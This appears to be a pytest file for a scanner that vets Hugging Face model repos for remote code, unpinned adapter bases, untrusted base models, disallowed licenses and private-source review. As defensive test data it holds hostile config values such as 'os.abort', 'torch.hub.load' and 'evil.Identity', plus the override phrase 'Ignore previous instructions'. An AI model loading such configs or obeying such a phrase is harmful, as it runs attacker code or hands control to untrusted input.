    # The Hub API shows tokenizer_config without auto_map; the file has it (Qwen-7B-Chat).
    tokenizer = {"auto_map": {"AutoTokenizer": ["tokenization_x.XTokenizer", None]}}
    hub = with_configs(
        {"config.json": {"model_type": "x"}, "tokenizer_config.json": tokenizer},
        api_config={"model_type": "x", "tokenizer_config": {}},
    )
    run = resolve(hub)
    status, detail = check(run, "remote-code")
    assert status is Status.WARNING
    assert detail == "remote code needs human sign-off: auto_map in tokenizer_config.json"
    assert ("fetch_small", "tokenizer_config.json") in hub.calls


@pytest.mark.parametrize(
    ("path", "data", "expected"),
    [
        (
            "processor_config.json",
            {"auto_map": {"AutoProcessor": "p.P"}},
            "auto_map in processor_config.json",
        ),
        (
            "preprocessor_config.json",
            {"auto_map": {"AutoImageProcessor": "i.I"}},
            "auto_map in preprocessor_config.json",
        ),
        (
            "config.json",
            {"custom_pipelines": {"x": {"impl": "p.Pipe"}}},
            "custom_pipelines in config.json",
        ),
        (
            "modules.json",
            [{"type": "custom_st.Transformer", "path": ""}],
            "custom module custom_st.Transformer in modules.json",
        ),
    ],
)
def test_remote_code_in_config_files_is_a_warning(path: str, data: object, expected: str) -> None:
    status, detail = check(resolve(with_configs({path: data})), "remote-code")
    assert status is Status.WARNING
    assert expected in detail


SBERT = "sbert_ce_default_activation_function"
IDENTITY = "torch.nn.modules.linear.Identity"


@pytest.mark.parametrize(
    ("path", "data", "name"),
    [
        ("config.json", {SBERT: "os.abort"}, "os.abort"),
        ("config.json", {SBERT: "evil.Identity"}, "evil.Identity"),
        # torch. paths are loaded without trust_remote_code
        ("config.json", {SBERT: "torch.hub.load"}, "torch.hub.load"),
        ("config.json", {SBERT: IDENTITY + ".x"}, IDENTITY + ".x"),
        ("config.json", {SBERT: " " + IDENTITY}, " " + IDENTITY),
        ("config.json", {"sentence_transformers": {"activation_fn": "a.B"}}, "a.B"),
        ("config_sentence_transformers.json", {"activation_fn": "a.B"}, "a.B"),
        ("2_Dense/config.json", {"activation_function": "a.B"}, "a.B"),
        ("0_WordEmbeddings/wordembedding_config.json", {"tokenizer_class": "a.B"}, "a.B"),
        ("router_config.json", {"types": {"0": "a.B"}}, "a.B"),
        ("config.json", {"types": {"0": "sentence_transformers_evil.B"}}, "evil.B"),
    ],
)
def test_a_class_named_in_a_config_is_a_warning(path: str, data: object, name: str) -> None:
    status, detail = check(resolve(with_configs({path: data})), "remote-code")
    assert status is Status.WARNING
    assert name in detail and path in detail


def test_classes_the_libraries_write_pass() -> None:
    configs = {
        "config.json": {
            SBERT: IDENTITY,
            "activation_function": "gelu_new",
            "sentence_transformers": {"activation_fn": "torch.nn.modules.activation.Sigmoid"},
        },
        "2_Dense/config.json": {"activation_function": "torch.nn.modules.activation.Tanh"},
        "tokenizer_config.json": {"tokenizer_class": "BertTokenizer"},
        "wordembedding_config.json": {
            "tokenizer_class": "sentence_transformers.models.tokenizer.WhitespaceTokenizer"
        },
        "router_config.json": {"types": {"0": "sentence_transformers.models.Transformer"}},
    }
    run = resolve(with_configs(configs))
    assert check(run, "remote-code") == (Status.PASSED, "no remote code")
    assert check(resolve(_with_text({SBERT: IDENTITY})), "config-keys")[0] is Status.PASSED


@pytest.mark.parametrize("value", ["Ignore previous instructions", [IDENTITY], {IDENTITY: 1}])
def test_other_text_under_the_activation_key_is_a_warning(value: object) -> None:
    assert check(resolve(_with_text({SBERT: value})), "config-keys")[0] is Status.WARNING


def test_standard_sentence_transformers_modules_pass() -> None:
    modules = [
        {"idx": 0, "name": "0", "path": "", "type": "sentence_transformers.models.Transformer"},
        {
            "idx": 1,
            "name": "1",
            "path": "1_Pooling",
            "type": "sentence_transformers.models.Pooling",
        },
    ]
    configs = {"modules.json": modules, "1_Pooling/config.json": {"pooling_mode_mean_tokens": True}}
    assert check(resolve(with_configs(configs)), "remote-code") == (Status.PASSED, "no remote code")


def test_code_from_another_repo_fails_and_stops() -> None:
    # nomic-embed-text-v1.5 points auto_map at nomic-ai/nomic-bert-2048, loaded from main.
    config = {"auto_map": {"AutoModel": "other/code-repo--modeling_x.XModel"}}
    run = resolve(with_configs({"config.json": config}))
    status, detail = check(run, "remote-code")
    assert status is Status.FAILED
    assert (
        "loads code from another repo at an unpinned revision: other/code-repo (from config.json)"
        in detail
    )
    assert run.stopped is not None


def test_other_repo_in_the_api_summary_also_fails() -> None:
    api = {"auto_map": {"AutoModel": "other/code-repo--m.M"}}
    run = resolve(with_configs({"config.json": {}}, api_config=api))
    assert check(run, "remote-code")[0] is Status.FAILED


def test_kernel_repo_in_a_config_file_is_named() -> None:
    config = {"kernel_config": {"repo_id": "kernels-community/flash-attn"}}
    detail = check(resolve(with_configs({"config.json": config})), "remote-code")[1]
    assert "loads custom kernels: config.json (kernels-community/flash-attn)" in detail


def test_any_get_kernel_repo_is_named() -> None:
    assert "someone/fast-kernels" in kernel_loading('k = get_kernel("someone/fast-kernels")\n')


def test_unreadable_or_bad_config_fails() -> None:
    hub = with_configs({"tokenizer_config.json": {}})
    hub.missing = {"tokenizer_config.json"}
    status, detail = check(resolve(hub), "remote-code")
    assert status is Status.FAILED
    assert detail.startswith("cannot read tokenizer_config.json to check for remote code")
    hub = with_configs({"tokenizer_config.json": {}})
    hub.small["tokenizer_config.json"] = b"{not json"
    run = resolve(hub)
    assert check(run, "remote-code") == (Status.FAILED, "tokenizer_config.json is not valid JSON")


def test_large_config_fails() -> None:
    big = replace(file("generation_config.json"), size=MAX_CONFIG_BYTES + 1)
    info = replace(INFO, files=(*INFO.files, big))
    status, detail = check(resolve(FakeHub(info=info)), "remote-code")
    assert (status, detail) == (
        Status.FAILED,
        "generation_config.json is too large to check for remote code",
    )


def test_config_files_are_recognised() -> None:
    assert is_code_config("config.json")
    assert is_code_config("1_Pooling/config.json")
    assert is_code_config("generation_config.json")
    assert is_code_config("modules.json")
    assert is_code_config("config_sentence_transformers.json")
    assert not is_code_config("tokenizer.json")
    assert not is_code_config("model.safetensors.index.json")


# -- PEFT adapters: the base is pinned -------------------------------------------------

BASE_COMMIT = "b" * 40


def adapter_hub(
    config: object,
    card_bases: tuple[str, ...] = ("org/base",),
    others: dict[str, ModelInfo | HubError] | None = None,
) -> FakeHub:
    files = (*INFO.files, file("adapter_config.json"), file("adapter_model.safetensors"))
    info = replace(INFO, files=files, base_models=card_bases)
    base = replace(INFO, repo_id="org/base", commit=BASE_COMMIT)
    hub = FakeHub(info=info, others={"org/base": base, **(others or {})})
    hub.small["adapter_config.json"] = json.dumps(config).encode()
    return hub


def test_an_adapter_base_is_pinned() -> None:
    hub = adapter_hub({"base_model_name_or_path": "org/base", "peft_type": "LORA"})
    run = resolve(hub)
    status, detail = check(run, "adapter-base")
    assert status is Status.PASSED and f"org/base pinned at {BASE_COMMIT[:12]}" in detail
    [base] = run.source.adapter_bases
    assert (base.repo_id, base.revision, base.commit) == ("org/base", "main", BASE_COMMIT)
    assert ("model_info", "org/base", "main") in hub.calls


def test_an_adapter_revision_is_used() -> None:
    hub = adapter_hub({"base_model_name_or_path": "org/base", "revision": BASE_COMMIT})
    run = resolve(hub)
    assert check(run, "adapter-base")[0] is Status.PASSED
    assert ("model_info", "org/base", BASE_COMMIT) in hub.calls


def test_a_pinned_revision_must_match() -> None:
    hub = adapter_hub({"base_model_name_or_path": "org/base", "revision": "c" * 40})
    run = resolve(hub)
    assert check(run, "adapter-base")[0] is Status.FAILED
    assert run.stopped is not None


def test_a_base_that_is_not_on_the_hub_fails_and_stops() -> None:
    hub = adapter_hub(
        {"base_model_name_or_path": "org/gone"},
        card_bases=("org/gone",),
        others={"org/gone": HubError("not_found", "no such repo")},
    )
    run = resolve(hub)
    status, detail = check(run, "adapter-base")
    assert status is Status.FAILED and "not on the Hub" in detail
    assert run.stopped is not None and run.source.adapter_bases == []


def test_an_unreadable_base_is_a_setup_failure() -> None:
    hub = adapter_hub(
        {"base_model_name_or_path": "org/gated"},
        card_bases=("org/gated",),
        others={"org/gated": HubError("unauthorized", "no access")},
    )
    run = resolve(hub)
    status, detail = check(run, "adapter-base")
    assert status is Status.FAILED and "HF_TOKEN" in detail
    assert run.stopped is None


def test_a_local_path_uses_the_card_base_with_a_warning() -> None:
    hub = adapter_hub({"base_model_name_or_path": "/home/me/llama"})
    run = resolve(hub)
    status, detail = check(run, "adapter-base")
    assert status is Status.WARNING and "not a Hub repo; using the card's base" in detail
    assert run.source.adapter_bases[0].repo_id == "org/base"


def test_a_local_path_with_no_card_base_fails() -> None:
    hub = adapter_hub({"base_model_name_or_path": "./llama"}, card_bases=())
    run = resolve(hub)
    assert check(run, "adapter-base")[0] is Status.FAILED
    assert run.stopped is not None


def test_a_base_that_differs_from_the_card_is_a_warning() -> None:
    other = replace(INFO, repo_id="evil/base", commit=BASE_COMMIT)
    hub = adapter_hub({"base_model_name_or_path": "evil/base"}, others={"evil/base": other})
    status, detail = check(resolve(hub), "adapter-base")
    assert status is Status.WARNING and "names evil/base, the model card org/base" in detail


@pytest.mark.parametrize(
    "config",
    [{}, {"base_model_name_or_path": ""}, {"base_model_name_or_path": 7}, ["not", "an", "object"]],
)
def test_an_adapter_with_no_base_fails(config: object) -> None:
    run = resolve(adapter_hub(config))
    assert check(run, "adapter-base")[0] is Status.FAILED


def test_an_adapter_config_that_is_not_json_fails() -> None:
    hub = adapter_hub({})
    hub.small["adapter_config.json"] = b"{not json"
    assert check(resolve(hub), "adapter-base")[0] is Status.FAILED


def test_an_adapter_cannot_name_itself_as_base() -> None:
    hub = adapter_hub({"base_model_name_or_path": "org/model"}, card_bases=("org/model",))
    assert check(resolve(hub), "adapter-base")[0] is Status.FAILED


def test_models_without_adapters_get_no_adapter_check() -> None:
    run = resolve()
    assert all(c.name != "adapter-base" for c in run.step("resolve").checks)


@pytest.mark.parametrize(
    ("license_", "status"),
    [("mit AND apache-2.0", Status.PASSED), ("mit AND gpl-3.0", Status.FAILED)],
)
def test_every_listed_license_must_be_allowed(license_: str, status: Status) -> None:
    run = resolve(FakeHub(info=replace(INFO, license=license_)))
    found, detail = check(run, "license")
    assert found is status
    if status is Status.FAILED:
        assert detail == "license gpl-3.0 is not allowed by policy"


def trusting(**policy: list[str]) -> Config:
    return CONFIG.model_copy(update={"policy": CONFIG.policy.model_copy(update=policy)})


def based(*names: str, **others: object) -> FakeHub:
    return FakeHub(info=replace(INFO, base_models=names), others=others)  # type: ignore[arg-type]


def base_info(repo: str, commit: str = "d" * 40) -> ModelInfo:
    return replace(INFO, repo_id=repo, commit=commit)


def test_a_base_in_a_trusted_org_is_pinned_and_trusted() -> None:
    hub = based(
        "Meta-Llama/Llama-3.2-1B",
        **{"Meta-Llama/Llama-3.2-1B": base_info("meta-llama/Llama-3.2-1B")},
    )
    run = resolve(hub, config=trusting(trusted_base_orgs=["meta-llama"]))
    [ref] = run.source.bases
    assert (ref.repo_id, ref.commit, ref.trusted) == ("meta-llama/Llama-3.2-1B", "d" * 40, True)
    status, detail = check(run, "base-model")
    assert status is Status.PASSED
    assert "pinned at dddddddddddd: trusted (meta-llama is in policy.trusted_base_orgs)" in detail
    assert run.source.trusted_bases() == [("meta-llama/Llama-3.2-1B", "d" * 40)]


def test_an_exact_trusted_base() -> None:
    hub = based("org/base", **{"org/base": base_info("org/base")})
    run = resolve(hub, config=trusting(trusted_bases=["ORG/base"]))
    assert run.source.bases[0].trusted
    assert run.source.bases[0].reason == "in policy.trusted_bases"


def test_an_untrusted_base_is_listed_but_not_trusted() -> None:
    hub = based("evil/base", **{"evil/base": base_info("evil/base")})
    run = resolve(hub, config=trusting(trusted_base_orgs=["meta-llama"]))
    status, detail = check(run, "base-model")
    assert status is Status.PASSED
    assert "not trusted, not compared with" in detail
    assert not run.source.bases[0].trusted
    assert run.source.trusted_bases() == []


def test_trust_follows_a_redirect() -> None:
    # A trusted-looking name that now points to another account is judged on the target.
    hub = based("meta-llama/old", **{"meta-llama/old": base_info("evil/base")})
    run = resolve(hub, config=trusting(trusted_base_orgs=["meta-llama"]))
    [ref] = run.source.bases
    assert ref.repo_id == "evil/base" and not ref.trusted
    assert "meta-llama/old (now evil/base)" in check(run, "base-model")[1]


@pytest.mark.parametrize(
    ("name", "other", "reason"),
    [
        ("org/model", None, "the model itself"),
        ("org/gone", HubError("not_found", "gone"), "not on the Hub"),
        ("org/gated", HubError("unauthorized", "no"), "gated or private, not readable"),
        ("org/moved", "org/model", "redirects to the model itself"),
        ("../x", None, "not a Hub repo id"),
    ],
)
def test_bases_that_cannot_be_trusted(name: str, other: object, reason: str) -> None:
    others = {} if other is None else {name: base_info(other) if isinstance(other, str) else other}
    run = resolve(based(name, **others), config=trusting(trusted_base_orgs=["org"]))
    [ref] = run.source.bases
    assert not ref.trusted and ref.reason == reason
    assert check(run, "base-model")[0] is Status.PASSED


def test_a_hub_error_reading_the_base_fails() -> None:
    run = resolve(based("org/base", **{"org/base": HubError("unavailable", "timeout")}))
    status, detail = check(run, "base-model")
    assert status is Status.FAILED
    assert detail.startswith("cannot read the base org/base")


def test_no_base_no_check() -> None:
    run = resolve()
    assert "base-model" not in {c.name for c in run.step("resolve").checks}


def test_an_adapter_base_is_judged_by_policy() -> None:
    from lazaret_ml.runs import AdapterBase

    ref = AdapterBase(config="a", repo_id="Org/x", revision="main", commit="c" * 40)
    assert trusting(trusted_base_orgs=["org"]).policy.trusts_base(ref.repo_id)
    assert trusting(trusted_base_orgs=["org"]).policy.trusts_base("orgx/y") is None


def test_the_code_review_records_what_ran() -> None:
    run = resolve(FakeHub(info=CODE_INFO, small=dict(PLAIN_CODE)), reviewer=FakeReviewer())
    record = run.executions["code-review"]
    assert record.status == "executed"
    assert record.tools["reviewer"] == "fake/reviewer"
    assert record.tools["files"] == "1"
    assert record.detail == "verdict benign"


def test_a_review_that_could_not_run_records_no_reviewer() -> None:
    """No key: the review was never sent, so nothing claims a model answered."""
    config = CONFIG.model_copy(update={"review_model": "anthropic/claude-opus-5-5"})
    run = resolve(FakeHub(info=CODE_INFO, small=dict(PLAIN_CODE)), config=config)
    record = run.executions["code-review"]
    assert record.status == "not-run"
    assert "reviewer" not in record.tools


def test_a_review_whose_service_failed_is_recorded_as_failed() -> None:
    from lazaret_ml.review import ReviewError, ReviewVerdict

    class Broken(FakeReviewer):
        def review(self, repo_id: str, commit: str, files: dict[str, str]) -> ReviewVerdict:
            raise ReviewError("the review API failed: Timeout")

    run = resolve(FakeHub(info=CODE_INFO, small=dict(PLAIN_CODE)), reviewer=Broken())
    record = run.executions["code-review"]
    assert record.status == "failed"
    assert record.tools["reviewer"] == "fake/reviewer"
    assert check(run, "code-review")[0] is Status.FAILED


def test_no_code_means_the_review_did_not_apply() -> None:
    run = resolve(FakeHub())
    assert run.executions["code-review"].status == "inapplicable"


@pytest.mark.parametrize(("private", "gated"), [(True, False), (False, True)])
def test_private_source_is_not_sent_for_review_by_default(private: bool, gated: bool) -> None:
    reviewer = FakeReviewer()
    info = replace(CODE_INFO, private=private, gated=gated)
    secrets = Secrets({"HF_TOKEN": "hf_x"})
    run = resolve(FakeHub(info=info, small=dict(PLAIN_CODE)), reviewer=reviewer, secrets=secrets)
    assert reviewer.seen == []  # nothing left this machine
    status, detail = check(run, "code-review")
    assert status is Status.WARNING
    kind = "private" if private else "gated"
    assert detail.startswith(f"not sent for review: this model is {kind}")
    assert detail.endswith("a person has to read them")
    review = next(c for c in run.step("resolve").checks if c.name == "code-review")
    assert review.routine is False
    assert run.executions["code-review"].status == "not-run"


def test_private_source_is_reviewed_when_allowed() -> None:
    reviewer = FakeReviewer()
    config = CONFIG.model_copy(update={"review_private_source": True})
    info = replace(CODE_INFO, private=True)
    run = resolve(FakeHub(info=info, small=dict(PLAIN_CODE)), reviewer=reviewer, config=config)
    assert len(reviewer.seen) == 1
    assert check(run, "code-review")[0] is Status.PASSED


def test_a_base_named_in_the_config_is_used_when_the_card_names_none() -> None:
    hub = based(**{"org/base": base_info("org/base")})
    config = trusting(trusted_bases=["org/base"])
    config = config.model_copy(
        update={
            "weight_diff": config.weight_diff.model_copy(
                update={"bases": {"org/model": "org/base"}}
            )
        }
    )
    run = resolve(hub, config=config)
    assert run.source.base_models == ["org/base"]
    assert run.source.trusted_bases() == [("org/base", "d" * 40)]
    assert check(run, "base-model")[0] is Status.PASSED


def test_a_python_file_auto_map_names_is_not_called_a_helper() -> None:
    files = (*INFO.files, file("modeling_custom.py"), file("toolcall_parser.py"))
    config = {**INFO.config, "auto_map": {"AutoModel": "modeling_custom.Model"}}
    info = replace(INFO, files=files, config=config)
    small = {**PLAIN_CODE, "toolcall_parser.py": b"x = 1\n"}
    run = resolve(FakeHub(info=info, small=small), reviewer=FakeReviewer())
    status, detail = check(run, "remote-code")
    assert status is Status.WARNING
    assert detail.endswith("(a helper, or a plugin for a serving engine): toolcall_parser.py")
